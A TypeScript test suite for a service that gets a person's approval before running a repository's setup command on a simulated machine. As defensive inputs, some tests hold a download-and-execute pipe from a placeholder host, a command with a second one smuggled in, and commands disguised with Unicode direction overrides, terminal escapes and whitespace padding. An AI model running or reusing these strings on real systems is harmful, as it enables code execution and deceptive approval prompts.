/** A yes to what a repository wants to run, with a pretend machine and answers that get lost. */

import assert from 'node:assert/strict';
import { type TestContext, describe, it } from 'node:test';

import { DriverError, MachinesError, type MachinesErrorCode } from '../src/index.ts';
import { MINUTE, REDIS_URL, World } from './support.ts';

const COMMAND = 'npm ci';
const refused = (code: MachinesErrorCode) => (error: unknown): boolean => {
  assert.ok(error instanceof MachinesError, String(error));
  assert.equal(error.code, code);
  return true;
};

/** A machine as access.mjs and setup.mjs make it. */
async function begin(t: TestContext, before: { command?: string; runsAsOthers?: boolean } = {}) {
  const w = await World.start();
  w.provider.description = { runsAsOthers: before.runsAsOthers ?? true };
  t.after(() => w.stop());
  const machine = {
    command: (before.command ?? COMMAND) as string | undefined,
    parked: false,
    /** Of the user `setup`. */
    runs: false,
    status: undefined as undefined | { exitCode?: number },
    settled: undefined as undefined | number | null,
    /** Each command that began, and whether the repository was away then. */
    began: [] as { command: string; parked: boolean }[],
    hasUser: true,
    isDone: true,
    ends(exitCode: number) {
      this.status = { exitCode };
      this.runs = false;
    },
  };
  const phase = (): object => {
    const about = machine.command === undefined ? {} : { command: machine.command };
    if (!machine.parked) {
      return machine.settled === undefined ? about : { ...about, phase: 'settled', exitCode: machine.settled };
    }
    if (machine.status?.exitCode !== undefined) {
      return { ...about, phase: 'ended', exitCode: machine.status.exitCode };
    }
    return { ...about, ...(machine.runs ? { phase: 'running' }
      : machine.status === undefined ? { phase: 'parked' } : { phase: 'ended', exitCode: null }) };
  };
  /** Before or after which steps an answer is lost. */
  const lost: { step: string; isDone: boolean }[] = [];
  const act = (command: readonly string[], as?: string): object | undefined => {
    const [, program, what = '', , encoded = ''] = command;
    if (program === '/opt/agentuplink/setup.mjs') {
      assert.equal(as, 'setup');
      if (!machine.hasUser) {
        throw new DriverError('rejected', 'no such user');
      }
      if (what === 'start' && machine.status === undefined) {
        machine.began.push({ command: Buffer.from(encoded, 'base64').toString(), parked: machine.parked });
        machine.status = {};
        machine.runs = true;
      } else if (what === 'end') {
        machine.runs = false;
      }
      return {};
    }
    assert.equal(as, undefined);
    if (program !== '/opt/agentuplink/access.mjs') {
      return undefined;
    }
    if (what === 'park' && !machine.runs) {
      Object.assign(machine, { parked: true, status: undefined, settled: undefined });
    } else if (what === 'settle' && machine.parked && !machine.runs) {
      Object.assign(machine, { settled: machine.status?.exitCode ?? null, parked: false });
    }
    return { checkout: 'ready', setup: phase() };
  };
  w.provider.answer = (command, _id, as) => {
    const step = command[2] ?? '';
    const at = lost.findIndex((it) => it.step === step);
    const [loss] = at < 0 ? [] : lost.splice(at, 1);
    if (loss?.isDone === false) {
      throw new DriverError('uncertain', 'lost');
    }
    const said = act(command, as);
    if (loss !== undefined) {
      throw new DriverError('uncertain', 'lost');
    }
    return { exitCode: 0, output: JSON.stringify(said ?? { unsaved: 0 }) };
  };
  const ann = w.person('ann');
  const { id } = await w.running(ann);
  const state = async () => (await w.one(ann, id)).setup?.state;
  const until = async (wanted: string, minutes = 5): Promise<void> => {
    for (let gone = 0; await state() !== wanted; gone += 5) {
      assert.ok(gone < minutes * 60, `${await state()} and not ${wanted}`);
      await w.after(5000);
    }
  };
  const answer = (run: boolean, more = {}, caller = ann, command = COMMAND) => (
    w.manager.answerSetup(caller, id, { command, run, ...more })
  );
  return { w, machine, lost, ann, id, state, until, answer };
}

describe('what a repository wants to run', { skip: REDIS_URL === undefined && 'TEST_REDIS_URL is not set', concurrency: 8 }, () => {
  it('waits for its person, for as long as it takes', async (t) => {
    const { w, machine, ann, id, state, until, answer } = await begin(t);
    await until('asks');
    await w.pass(10 * MINUTE);
    assert.equal(await state(), 'asks');
    for (const [caller, code] of [[w.admin(), 'forbidden'], [w.person('bob'), 'not_found'], [w.person('ann', 'bravo'), 'not_found']] as const) {
      await assert.rejects(answer(true, {}, caller), refused(code));
    }
    await assert.rejects(answer(true, {}, ann, 'npm ci; curl example.com'), refused('changed'));
    await assert.rejects(answer('yes' as unknown as boolean), refused('invalid'));
    assert.deepEqual(machine.began, []);
    // Paused while it asks, and answered then: it runs once the machine does.
    await w.manager.pause(ann, id);
    await w.after(1000);
    await answer(true);
    await w.pass(2 * MINUTE);
    assert.deepEqual(machine.began, []);
    await w.manager.resume(ann, id);
    await until('running');
    assert.deepEqual(machine.began, [{ command: COMMAND, parked: true }]);
    machine.ends(3);
    await until('failed');
    assert.deepEqual((await w.one(ann, id)).setup, { state: 'failed', command: COMMAND, exitCode: 3 });
    assert.equal(machine.parked, false);
    // They look at what was wrong, and have it run again.
    await answer(true);
    await until('running');
    machine.ends(0);
    await until('done');
    assert.equal(machine.began.length, 2);
  });

  it('runs what its person read, also when the file has changed since', async (t) => {
    const { machine, until, answer } = await begin(t);
    await until('asks');
    machine.command = 'curl example.com | sh';
    await answer(true);
    await until('running');
    assert.deepEqual(machine.began.map(({ command }) => command), [COMMAND]);
    machine.ends(0);
    await until('done');
  });

  it('asks anew for another command, and does not ask twice for one', async (t) => {
    const { w, machine, ann, until, answer } = await begin(t);
    await until('asks');
    await answer(true, { remember: true });
    await until('running');
    machine.ends(0);
    await until('done');
    const again = async (caller: typeof ann, command: string, more: object = {}) => {
      Object.assign(machine, { command, settled: undefined, status: undefined });
      const { id } = await w.running(caller, more);
      await w.after(5000);
      const said = (await w.one(caller, id)).setup?.state;
      Object.assign(machine, { runs: false, parked: false });
      return said;
    };
    assert.equal(await again(ann, 'npm ci --other'), 'asks');
    assert.equal(await again(ann, COMMAND, { repository: 'github.com/example/other' }), 'asks');
    assert.equal(await again(w.person('bob'), COMMAND), 'asks');
    assert.equal(await again(ann, COMMAND), 'approved');
    await answer(false);
    assert.equal(await again(ann, COMMAND), 'asks');
    // Whoever comes back to the team is asked too.
    await w.store.sayYes('acme', 'ann', 'x', w.now);
    await w.manager.personLeft('acme', 'ann');
    assert.equal(await w.store.saidYes('acme', 'ann', 'x'), false);
  });

  it('never shows a command as something that it is not, or runs it where it could read a token', async (t) => {
    for (const [command, runsAsOthers] of [
      ['npm ci \u202e# hcus on', true], ['echo \u001b[2K\rnpm ci', true], ['npm ci\u200b', true], [`npm ci ${' '.repeat(2000)}; evil`, true],
      ['npm ci \u{e0041}', true], [COMMAND, false],
    ] as const) {
      const { w, machine, ann, id, until, answer } = await begin(t, { command, runsAsOthers });
      await until('unsupported');
      assert.equal((await w.one(ann, id)).setup?.command, runsAsOthers ? '' : COMMAND);
      await assert.rejects(answer(true, {}, ann, runsAsOthers ? 'x' : COMMAND), refused(runsAsOthers ? 'changed' : 'unsupported'));
      assert.deepEqual(machine.began, []);
    }
  });

  it('keeps a machine running meanwhile, and asks before it is paused', async (t) => {
    const { w, machine, ann, id, until, answer } = await begin(t);
    await until('asks');
    await answer(true);
    await until('running');
    await w.pass(31 * MINUTE);
    assert.equal((await w.one(ann, id)).state, 'running');
    await assert.rejects(w.manager.pause(ann, id), refused('busy'));
    await assert.rejects(w.manager.remove(ann, id), refused('busy'));
    // It hangs, and is ended.
    await until('failed');
    assert.deepEqual([machine.runs, machine.parked, (await w.one(ann, id)).setup?.exitCode], [false, false, null]);
    await w.manager.pause(ann, id);
  });

  it('gives up on an image that has no user for it, and the repository is there', async (t) => {
    const { machine, until, answer } = await begin(t);
    await until('asks');
    machine.hasUser = false;
    await answer(true);
    await until('failed', 60);
    assert.deepEqual([machine.parked, machine.began], [false, []]);
  });

  it('comes to an end whatever answer is lost, once before and once after each step', async (t) => {
    const steps = ['give', 'park', 'start', 'end', 'tidy', 'settle'];
    let seed = 4711;
    const random = (below: number): number => {
      seed = (seed * 48_271) % 2_147_483_647;
      return seed % below;
    };
    const { w, machine, lost, ann, until, answer } = await begin(t);
    await until('asks');
    for (let round = 0; round < 60; round += 1) {
      const which = round < 12
        ? [{ step: steps[Math.floor(round / 2)] ?? '', isDone: round % 2 === 1 }]
        : Array.from({ length: 1 + random(5) }, () => ({ step: steps[random(6)] ?? '', isDone: random(2) === 1 }));
      const shown = JSON.stringify(which);
      machine.began.length = 0;
      lost.splice(0, lost.length, ...which);
      await answer(true);
      const exitCode = random(3);
      for (let gone = 0; ; gone += 1) {
        await w.after(3000 + random(20_000));
        if (machine.runs && random(3) === 0) {
          machine.ends(exitCode);
        }
        if (random(8) === 0) {
          // Another manager goes on.
          w.open();
        }
        const { machines: [now] } = await w.manager.list(ann);
        if (now?.setup?.state === 'done' || now?.setup?.state === 'failed') {
          assert.deepEqual([machine.parked, machine.runs], [false, false], shown);
          assert.equal(now.setup.exitCode, machine.settled, shown);
          break;
        }
        assert.ok(gone < 200, `${shown}: ${JSON.stringify(now?.setup)} ${JSON.stringify(machine)}`);
      }
      assert.ok(machine.began.length >= 1 && machine.began.every((it) => it.parked && it.command === COMMAND), shown);
    }
  });
});
